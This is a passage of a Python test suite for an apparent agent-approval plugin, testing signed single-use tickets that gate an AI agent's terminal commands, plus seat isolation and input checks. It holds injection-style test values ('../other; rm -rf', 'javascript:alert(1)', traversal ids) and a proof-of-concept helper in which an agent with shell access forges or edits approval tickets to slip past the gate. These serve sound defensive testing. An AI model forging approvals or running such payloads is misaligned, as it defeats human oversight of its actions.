            {"seat": "CFO", "type": "profile_route", "profile": "../other; rm -rf"}]}}}
        with self.assertRaises(self.dp.DelegationRouteError):
            self.provider.route_task({"seat": "CFO", "goal": "x", "task_id": self._assigned("CFO")}, cfg)
        self.assertTrue(ds.validate_seat_config({"seat": "CFO", "type": "profile_route", "profile": "a b"}, {}))

    def test_task_id_offered_when_a_profile_seat_exists(self):
        self.assertIn("task_id", self.provider.task_parameters(self.CONFIG))

    def test_install_pins_release_without_git_and_reply_line_is_separate(self):
        import seat_profiles as sp
        from unittest import mock
        with mock.patch.object(sp, "install_revision", return_value=None):
            out = sp.install_commands(["cfo-agent"], source=sp.DEFAULT_SOURCE)
        self.assertRegex(out["bash"], r"--ref v\d+\.\d+\.\d+ --enable")
        for shell in ("bash", "powershell"):
            self.assertNotIn("allow_gateway_injection", out[shell])
            self.assertIn("allow_gateway_injection true", out[shell + "_replies"])


class TestTicketsSingleUseAndSessionBound(_RegistryCase):
    """#19 (rest): session binding at first use, single use, and the
    Stage 2 consume primitive (atomic under concurrency)."""

    ARGS = {"command": "deploy build-7"}

    def _ticket(self):
        t = self._task("Deploy", approval_required=True, tool_name="terminal", arguments=self.ARGS)
        self.assertTrue(tasks_mod.approve_task(t, "owner", minted_via="slash"))
        tok = tasks_mod.get_live_token(t, "terminal", tasks_mod.canonical_args_hash(self.ARGS))
        return t, tok["token_id"]

    def _decide(self, session):
        return gate_mod.decide_pre_tool_call("terminal", self.ARGS, session_id=session, db_path=self.db)

    def test_first_use_binds_session_other_session_and_reuse_would_block(self):
        self._ticket()
        self.assertEqual(self._decide("sess-A")["decision"], "would_allow")
        other = self._decide("sess-B")
        self.assertEqual((other["decision"], other["reason"]), ("would_block", "token_session_mismatch"))
        again = self._decide("sess-A")
        self.assertEqual((again["decision"], again["reason"]), ("would_block", "token_used"))

    def test_concurrent_first_matches_bind_once(self):
        _t, tok = self._ticket()
        out = self._race(lambda s: tasks_mod.note_token_match(tok, s), ("sess-A",), ("sess-B",))
        self.assertEqual(sorted(out), ["first", "other_session"])

    def test_consume_is_single_use_under_concurrency(self):
        for _ in range(20):
            _t, tok = self._ticket()
            out = self._race(lambda: tasks_mod.consume_token(tok, "sess-A"), (), ())
            self.assertEqual(sorted(out), [False, True])
            self.assertIsNone(tasks_mod.find_live_token("terminal", tasks_mod.canonical_args_hash(self.ARGS)))
            self.ARGS = {"command": "deploy build-%d" % (_ + 100)}

    def test_consume_refuses_wrong_session_dead_task_and_expired(self):
        t, tok = self._ticket()
        tasks_mod.note_token_match(tok, "sess-A")
        self.assertFalse(tasks_mod.consume_token(tok, "sess-B"))
        self.ARGS = {"command": "deploy build-8"}
        t2, tok2 = self._ticket()
        tasks_mod.move_to_assigned(t2)
        tasks_mod.update_task_status(t2, "running", actor="t")
        tasks_mod.update_task_status(t2, "failed", actor="t")
        self.assertFalse(tasks_mod.consume_token(tok2, "sess-A"))
        self.ARGS = {"command": "deploy build-9"}
        _t3, tok3 = self._ticket()
        import sqlite3
        c = sqlite3.connect(self.db)
        c.execute("UPDATE approval_tokens SET expires_at = '2000-01-01T00:00:00+00:00' WHERE token_id = ?", (tok3,))
        c.commit(); c.close()
        self.assertFalse(tasks_mod.consume_token(tok3, "sess-A"))

    def test_v3_registry_migrates_to_v4(self):
        import sqlite3
        c = sqlite3.connect(self.db)
        # Rebuild the v3 table shape (older SQLite can't DROP COLUMN here).
        keep = ("token_id, task_id, tool_name, args_hash, approved_by, approved_at, "
                "expires_at, used_at, status, minted_via")
        c.execute("CREATE TABLE tok_v3 AS SELECT %s FROM approval_tokens" % keep)
        c.execute("DROP TABLE approval_tokens")
        c.execute("ALTER TABLE tok_v3 RENAME TO approval_tokens")
        c.execute("UPDATE schema_version SET version = 3")
        c.commit(); c.close()
        tasks_mod.init_db()
        self._ticket()
        self.assertEqual(self._decide("s")["decision"], "would_allow")


class TestSignedTickets(_RegistryCase):
    """#14 (partial): tickets are HMAC-signed with an owner key. A row
    written straight into the registry, or an approved row edited after
    signing, never authorizes."""

    ARGS = {"command": "wire 5000 to acct-9"}

    def setUp(self):
        super().setUp()
        self._old_key_env = os.environ.pop(tasks_mod.TICKET_KEY_ENV, None)

    def tearDown(self):
        os.environ.pop(tasks_mod.TICKET_KEY_ENV, None)
        if self._old_key_env is not None:
            os.environ[tasks_mod.TICKET_KEY_ENV] = self._old_key_env
        super().tearDown()

    def _hash(self, args=None):
        return tasks_mod.canonical_args_hash(args or self.ARGS)

    def _decide(self, args=None):
        return gate_mod.decide_pre_tool_call("terminal", args or self.ARGS, session_id="s", db_path=self.db)

    def _sql(self, sql, params=()):
        import sqlite3
        c = sqlite3.connect(self.db)
        c.execute(sql, params)
        c.commit(); c.close()

    def _forge(self, task_id, args=None, signature=None):
        """The review #14 PoC: an agent with a shell writes a ticket row."""
        from datetime import datetime, timedelta, timezone
        now = datetime.now(timezone.utc)
        self._sql(
            "INSERT INTO approval_tokens (token_id, task_id, tool_name, args_hash, approved_by, "
            "approved_at, expires_at, used_at, status, minted_via, signature) "
            "VALUES (?, ?, 'terminal', ?, 'owner', ?, ?, NULL, 'live', 'slash', ?)",
            ("forged-1", task_id, self._hash(args), now.isoformat(),
             (now + timedelta(minutes=30)).isoformat(), signature))

    def _running_task(self):
        t = self._task("Pay", approval_required=True, tool_name="terminal", arguments=self.ARGS)
        self._sql("UPDATE tasks SET status = 'approved' WHERE id = ?", (t,))
        return t

    def test_minted_ticket_is_signed_and_key_is_owner_only(self):
        t = self._task("Pay", approval_required=True, tool_name="terminal", arguments=self.ARGS)
        self.assertTrue(tasks_mod.approve_task(t, "owner", minted_via="slash"))
        tok = tasks_mod.get_live_token(t, "terminal", self._hash())
        self.assertIsNotNone(tok)
        self.assertRegex(tok["signature"], r"^[0-9a-f]{64}$")
        self.assertEqual(tasks_mod.ticket_signature_state(tok), "ok")
        key = tasks_mod.ticket_key_path()
        self.assertEqual(key.parent, Path(self.db).parent)
        if os.name == "posix":
            self.assertEqual(key.stat().st_mode & 0o777, 0o600)
        self.assertEqual(self._decide()["decision"], "would_allow")

    def test_direct_sqlite_insert_does_not_authorize(self):
        t = self._running_task()
        self._forge(t)
        self.assertIsNone(tasks_mod.find_live_token("terminal", self._hash()))
        self.assertIsNone(tasks_mod.get_live_token(t, "terminal", self._hash()))
        d = self._decide()
        self.assertEqual((d["decision"], d["reason"]), ("would_block", "token_unsigned"))
        self.assertFalse(tasks_mod.consume_token("forged-1", "s"))
        self.assertEqual(tasks_mod.token_status_for("terminal", self.ARGS), "none")

    def test_guessed_signature_is_forged(self):
        t = self._running_task()
        tasks_mod.mint_approval_token(t, "terminal", {"other": 1}, "owner", "slash")  # creates the key
        self._forge(t, signature="ab" * 32)
        d = self._decide()
        self.assertEqual((d["decision"], d["reason"]), ("would_block", "token_forged"))
        self.assertFalse(tasks_mod.consume_token("forged-1", "s"))

    def test_signature_from_another_key_is_forged(self):
        import hashlib, hmac
        t = self._running_task()
        tasks_mod.mint_approval_token(t, "terminal", {"other": 1}, "owner", "slash")
        self._forge(t)
        import sqlite3
        c = sqlite3.connect(self.db); c.row_factory = sqlite3.Row
        row = dict(c.execute("SELECT * FROM approval_tokens WHERE token_id = 'forged-1'").fetchone())
        c.close()
        msg = "\x1f".join(str(row[f]) for f in tasks_mod._SIGNED_FIELDS)
        sig = hmac.new(b"x" * 32, msg.encode(), hashlib.sha256).hexdigest()
        self._sql("UPDATE approval_tokens SET signature = ? WHERE token_id = 'forged-1'", (sig,))
        self.assertEqual(self._decide()["reason"], "token_forged")

    def test_editing_a_signed_ticket_breaks_it(self):
        for field, value in (("args_hash", None), ("tool_name", "terminal"), ("approved_by", "agent"),
                             ("task_id", None), ("minted_via", "dashboard")):
            with self.subTest(field=field):
                self.ARGS = {"command": "wire to %s" % field}
                t = self._task("Pay", approval_required=True, tool_name="terminal", arguments=self.ARGS)
                self.assertTrue(tasks_mod.approve_task(t, "owner", minted_via="slash"))
                tok = tasks_mod.get_live_token(t, "terminal", self._hash())["token_id"]
                if field == "args_hash":
                    # Re-point an approved ticket at a different action.
                    new_args = {"command": "wire 99999 to attacker"}
                    self._sql("UPDATE approval_tokens SET args_hash = ? WHERE token_id = ?",
                              (self._hash(new_args), tok))
                    self.assertEqual(self._decide(new_args)["reason"], "token_forged")
                    continue
                if field == "task_id":
                    other = self._running_task()
                    value = other
                if field == "tool_name":
                    # Same tool, but bump the expiry instead (extend a ticket's life).
                    self._sql("UPDATE approval_tokens SET expires_at = '2999-01-01T00:00:00+00:00' WHERE token_id = ?",
                              (tok,))
                else:
                    self._sql("UPDATE approval_tokens SET %s = ? WHERE token_id = ?" % field, (value, tok))
                self.assertIsNone(tasks_mod.find_live_token("terminal", self._hash()))
                self.assertEqual(self._decide()["reason"], "token_forged")

    def test_missing_key_is_unverifiable_not_allowed(self):
        t = self._task("Pay", approval_required=True, tool_name="terminal", arguments=self.ARGS)
        self.assertTrue(tasks_mod.approve_task(t, "owner", minted_via="slash"))
        tasks_mod.ticket_key_path().unlink()
        d = self._decide()
        self.assertEqual((d["decision"], d["reason"]), ("would_block", "token_unverifiable"))
        self.assertIsNone(tasks_mod.get_live_token(t, "terminal", self._hash()))

    def test_key_file_override_and_unwritable_key_refuses_to_mint(self):
        alt = os.path.join(self._tmp.name, "elsewhere", "owner.key")
        os.environ[tasks_mod.TICKET_KEY_ENV] = alt
        t = self._task("Pay", approval_required=True, tool_name="terminal", arguments=self.ARGS)
        self.assertTrue(tasks_mod.approve_task(t, "owner", minted_via="slash"))
        self.assertTrue(os.path.exists(alt))
        self.assertFalse(os.path.exists(os.path.join(self._tmp.name, tasks_mod.TICKET_KEY_NAME)))
        self.assertEqual(self._decide()["decision"], "would_allow")
        # A key path that cannot be created: no unsigned ticket is minted.
        blocker = os.path.join(self._tmp.name, "afile")
        Path(blocker).write_text("x")
        os.environ[tasks_mod.TICKET_KEY_ENV] = os.path.join(blocker, "k.key")
        self.assertIsNone(tasks_mod.mint_approval_token(t, "terminal", {"n": 2}, "owner", "slash"))

    def test_short_key_is_rejected(self):
        Path(tasks_mod.ticket_key_path()).write_bytes(b"short")
        t = self._task("Pay", approval_required=True, tool_name="terminal", arguments=self.ARGS)
        self.assertIsNone(tasks_mod.mint_approval_token(t, "terminal", self.ARGS, "owner", "slash"))

    def test_reapproval_replaces_a_forged_live_row(self):
        t = self._running_task()
        self._forge(t)
        tok = tasks_mod.mint_approval_token(t, "terminal", self.ARGS, "owner", "slash")
        self.assertIsNotNone(tok)
        self.assertNotEqual(tok, "forged-1")
        self.assertEqual(self._decide()["decision"], "would_allow")
        import sqlite3
        c = sqlite3.connect(self.db)
        st = c.execute("SELECT status FROM approval_tokens WHERE token_id = 'forged-1'").fetchone()[0]
        c.close()
        self.assertEqual(st, "revoked")

    def test_concurrent_first_mint_shares_one_key(self):
        for i in range(20):
            k = tasks_mod.ticket_key_path()
            if k.exists():
                k.unlink()
            out = self._race(lambda: tasks_mod._load_ticket_key(create=True), (), ())
            self.assertEqual(len(set(out)), 1)
            self.assertIsNotNone(out[0])

    def test_v4_registry_migrates_to_v5_and_old_live_rows_stop_authorizing(self):
        t = self._task("Pay", approval_required=True, tool_name="terminal", arguments=self.ARGS)
        self.assertTrue(tasks_mod.approve_task(t, "owner", minted_via="slash"))
        import sqlite3
        c = sqlite3.connect(self.db)
        keep = ("token_id, task_id, tool_name, args_hash, approved_by, approved_at, "
                "expires_at, used_at, status, minted_via, bound_session, first_matched_at")
        c.execute("CREATE TABLE tok_v4 AS SELECT %s FROM approval_tokens" % keep)
        c.execute("DROP TABLE approval_tokens")
        c.execute("ALTER TABLE tok_v4 RENAME TO approval_tokens")
        c.execute("UPDATE schema_version SET version = 4")
        c.commit(); c.close()
        tasks_mod.init_db()
        c = sqlite3.connect(self.db)
        self.assertEqual(c.execute("SELECT version FROM schema_version").fetchone()[0], 8)
        c.close()
        self.assertEqual(self._decide()["reason"], "token_unsigned")
        # A fresh approval of the same action mints a signed ticket.
        self.assertIsNotNone(tasks_mod.mint_approval_token(t, "terminal", self.ARGS, "owner", "slash"))
        self.assertEqual(self._decide()["decision"], "would_allow")


class TestSeatIsolation(unittest.TestCase):
    """#29: in "one profile per seat" mode each seat profile sees and uses
    only its own seat's tasks and tickets; the head seat's profile and the
    owner surfaces see everything. Single-profile mode is unchanged."""

    ACTION = {"command": "rotate prod db password"}

    def setUp(self):
        import seat_profiles as sp
        self.sp = sp
        self._tmp = tempfile.TemporaryDirectory()
        self.root = Path(self._tmp.name) / "root"
        shared = self.root / "plugins" / "ceo-pack"
        shared.mkdir(parents=True)
        self.db = str(shared / tasks_mod.DB_NAME)
        self._env = {k: os.environ.get(k) for k in ("CEO_PACK_TASK_DB", "HERMES_HOME", tasks_mod.TICKET_KEY_ENV)}
        os.environ.pop(tasks_mod.TICKET_KEY_ENV, None)
        os.environ["CEO_PACK_TASK_DB"] = self.db
        self._head = orch.get_head_seat()
        self.as_profile("default")
        tasks_mod.init_db()
        (shared / tasks_mod.ORG_STATE_FILE).write_text(json.dumps({"mode": "seats"}))
        sp.save({"CEO": "ceo", "CFO": "cfo", "CTO": "cto"})
        # Owner-side setup (no scoping needed to create / approve).
        self.cfo_task = self._task("CFO")
        self.cto_task = self._task("CTO", action=True)

    def tearDown(self):
        orch.set_head_seat(self._head)
        for k, v in self._env.items():
            if v is None:
                os.environ.pop(k, None)
            else:
                os.environ[k] = v
        self._tmp.cleanup()

    def as_profile(self, name):
        home = self.root if name == "default" else self.root / "profiles" / name
        home.mkdir(parents=True, exist_ok=True)
        os.environ["HERMES_HOME"] = str(home)

    def _task(self, seat, action=False):
        run = tasks_mod.create_task_run("goal " + seat, seat)
        kw = {"approval_required": True, "tool_name": "terminal", "arguments": self.ACTION} if action else {}
        t = tasks_mod.create_task(run, seat, "%s work" % seat, **kw)
        if action:
            self.assertTrue(tasks_mod.approve_task(t, "owner", minted_via="slash"))
        return t

    def _list(self):
        out = _call(tools_mod.ceo_task_list, status="proposed")
        out2 = _call(tools_mod.ceo_task_list, status="approved")
        return {t["task_id"] for t in out["tasks"] + out2["tasks"]}

    def _gate(self):
        return gate_mod.decide_pre_tool_call("terminal", self.ACTION, session_id="s", db_path=self.db)

    def test_single_profile_mode_is_unscoped(self):
        (self.root / "plugins" / "ceo-pack" / tasks_mod.ORG_STATE_FILE).write_text(json.dumps({"mode": "single"}))
        self.as_profile("cfo")
        self.assertIsNone(tasks_mod.caller_seats())
        self.assertEqual(self._list(), {self.cfo_task, self.cto_task})

    def test_current_profile_names(self):
        self.as_profile("default")
        self.assertEqual(tasks_mod.current_profile(), "default")
        self.as_profile("cfo")
        self.assertEqual(tasks_mod.current_profile(), "cfo")

    def test_seat_profile_sees_only_its_own_tasks(self):
        self.as_profile("cfo")
        self.assertEqual(tasks_mod.caller_seats(), frozenset({"CFO"}))
        self.assertEqual(self._list(), {self.cfo_task})
        self.assertEqual(_call(tools_mod.ceo_task_list, seat="CTO")["tasks"], [])
        self.assertEqual(_call(tools_mod.ceo_task_status, task_id=self.cfo_task)["status"], "success")
        for fn, kw in ((tools_mod.ceo_task_status, {}), (tools_mod.ceo_task_complete, {}),
                       (tools_mod.ceo_task_assign, {"owner": "cfo"})):
            out = _call(fn, task_id=self.cto_task, **kw)
            self.assertEqual(out["status"], "error", fn.__name__)
            self.assertIn("not found", out["error"])
        run = tasks_mod.get_task(self.cto_task)["run_id"]
        self.assertEqual(_call(tools_mod.ceo_run_status, run_id=run)["status"], "error")
        self.assertEqual(tasks_mod.get_task(self.cto_task)["status"], "approved")   # untouched

    def test_head_seat_profile_sees_everything(self):
        self.as_profile("ceo")
        self.assertIsNone(tasks_mod.caller_seats())
        self.assertEqual(self._list(), {self.cfo_task, self.cto_task})
        orch.set_head_seat("CFO")
        self.as_profile("cfo")
        self.assertIsNone(tasks_mod.caller_seats())
        self.as_profile("ceo")
        self.assertEqual(tasks_mod.caller_seats(), frozenset({"CEO"}))

    def test_unbound_profile_and_corrupt_seat_map_see_nothing(self):
        self.as_profile("intern")
        self.assertEqual(tasks_mod.caller_seats(), frozenset())
        self.assertEqual(self._list(), set())
        self.assertEqual(self._gate()["decision"], "would_block")
        self.sp.bindings_path().write_text("{not json")
        self.as_profile("cfo")
        self.assertEqual(tasks_mod.caller_seats(), frozenset())
        self.as_profile("ceo")
        self.assertEqual(tasks_mod.caller_seats(), frozenset())

    def test_other_seats_ticket_never_matches(self):
        self.as_profile("cfo")
        d = self._gate()
        self.assertEqual((d["decision"], d["reason"]), ("would_block", "no_token"))
        tok = tasks_mod.get_live_token(self.cto_task, "terminal", tasks_mod.canonical_args_hash(self.ACTION))
        self.assertFalse(tasks_mod.consume_token(tok["token_id"], "s", seats=tasks_mod.caller_seats()))
        self.as_profile("cto")
        self.assertEqual(self._gate()["decision"], "would_allow")

    def test_head_seat_matches_any_ticket(self):
        self.as_profile("ceo")
        self.assertEqual(self._gate()["decision"], "would_allow")

    def test_observation_only_for_own_seats_tasks(self):
        h = tasks_mod.canonical_args_hash(self.ACTION)
        self.as_profile("cfo")
        self.assertIsNone(tasks_mod.record_observation("terminal", h, "success",
                                                       seats=tasks_mod.caller_seats()))
        self.assertEqual(tasks_mod.get_observations(self.cto_task), [])
        hooks = _load_hooks("ceo_pack_iso_hooks")
        hooks._observe_recorded_action("terminal", self.ACTION, {"status": "success"}, "s")
        self.assertEqual(tasks_mod.get_observations(self.cto_task), [])
        self.as_profile("cto")
        hooks._observe_recorded_action("terminal", self.ACTION, {"status": "success"}, "s")
        self.assertEqual(len(tasks_mod.get_observations(self.cto_task)), 1)

    def test_delegation_refuses_other_seats_task(self):
        import delegation_provider as dp
        cfg = {"backends": {"ceo_pack": {"seats": [
            {"seat": "CTO", "type": "profile_route", "profile": "cto"}]}}}
        tasks_mod.move_to_assigned(self.cto_task)
        self.as_profile("cfo")
        with self.assertRaises(dp.DelegationRouteError):
            dp.CEODelegationProvider().route_task({"seat": "CTO", "goal": "x", "task_id": self.cto_task}, cfg)
        self.as_profile("ceo")
        route = dp.CEODelegationProvider().route_task({"seat": "CTO", "goal": "x", "task_id": self.cto_task}, cfg)
        self.assertEqual(route["profile"], "cto")

    def test_owner_slash_commands_are_not_scoped(self):
        self.as_profile("cfo")
        t = self._task("CTO")
        tasks_mod.move_to_assigned(t)
        tasks_mod.update_task_status(t, "running", actor="t")
        tasks_mod.complete_task(t, actor="t")
        hooks = _load_hooks("ceo_pack_iso_hooks2")
        out = hooks._task_verify_command(t)
        self.assertIn("erified", out)
        self.assertEqual(tasks_mod.get_task(t)["status"], "verified")


class TestAvatarsNeverFetchRemoteUrls(unittest.TestCase):
    """#25 (rest): the dashboard only hands the browser an inline image as
    a seat avatar, never a remote URL a viewer's browser would contact."""

    PNG = ("data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk"
           "YPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==")

    def setUp(self):
        self.api = _load_dashboard()
        self._saved = dict(orch.SEAT_DISPLAY)

    def tearDown(self):
        orch.SEAT_DISPLAY.clear()
        orch.SEAT_DISPLAY.update(self._saved)

    def _url(self, avatar):
        return self.api._seat_node({"seat": "CFO", "display_name": "Sam", "avatar": avatar})["avatar_url"]

    def test_only_inline_raster_images_reach_the_browser(self):
        self.assertEqual(self._url(self.PNG), self.PNG)
        for bad in ("https://tracker.example/pixel.png?viewer=1", "http://x/a.png", "//x/a.png",
                    "/local/a.png", "poseidon.png", "javascript:alert(1)",
                    "data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=", "data:text/html;base64,PGI+",
                    "data:image/png;base64,ab cd", "data:image/png,rawbytes", None, 42):
            self.assertIsNone(self._url(bad), bad)

    def test_inline_image_is_accepted_by_install_config_but_capped(self):
        self.assertEqual(orch.set_seat_display("CFO", avatar=self.PNG), (True, None))
        self.assertEqual(orch.get_seat_display("CFO")["avatar"], self.PNG)
        huge = "data:image/png;base64," + "A" * (orch._AVATAR_DATA_MAX)
        self.assertFalse(orch.set_seat_display("CFO", avatar=huge)[0])
        self.assertIsNone(self._url(huge))


class TestChatSessionsStayWithTheirSeat(_RegistryCase):
    """#32 (rest): a chat session belongs to the seat it opened with, and
    the chat route only accepts well-formed session ids."""

    def setUp(self):
        super().setUp()
        self.api = _load_dashboard()
        self.api._DB_READY = False

    def _turn(self, seat, sid, text="hello", phase="submit"):
        return self.api.chat_turn_route({"seat": seat, "session_id": sid, "text": text, "phase": phase})

    def test_turn_for_another_seat_never_attaches(self):
        first = self._turn("CFO", "sess-123")["task"]
        self.assertEqual(first["seat"], "CFO")
        with self.assertRaises(self.api.HTTPException) as cm:
            self._turn("CTO", "sess-123", "now as CTO")
        self.assertEqual(cm.exception.status_code, 409)
        with self.assertRaises(tasks_mod.ChatSeatMismatch):
            tasks_mod.record_chat_turn("CTO", "sess-123", "x")
        hist = tasks_mod.get_task_history(first["id"])
        self.assertFalse(any("now as CTO" in (h.get("note") or "") for h in hist))
        self.assertEqual(self._turn("CFO", "sess-123", "again")["task"]["id"], first["id"])

    def test_malformed_session_ids_are_refused(self):
        for bad in ("", " ", "../../etc", "a b", "x" * 200, "sess\n2", "-lead", "s;drop"):
            with self.assertRaises(self.api.HTTPException, msg=repr(bad)) as cm:
                self._turn("CFO", bad)
            self.assertEqual(cm.exception.status_code, 400)
        for good in ("20261204_101010_ab12", "3f2c9a1e-7b4d-4c2a-9e0f-1a2b3c4d5e6f", "sess:1.2@host"):
            self.assertEqual(self._turn("CFO", good)["task"]["seat"], "CFO")


if __name__ == "__main__":
    unittest.main()
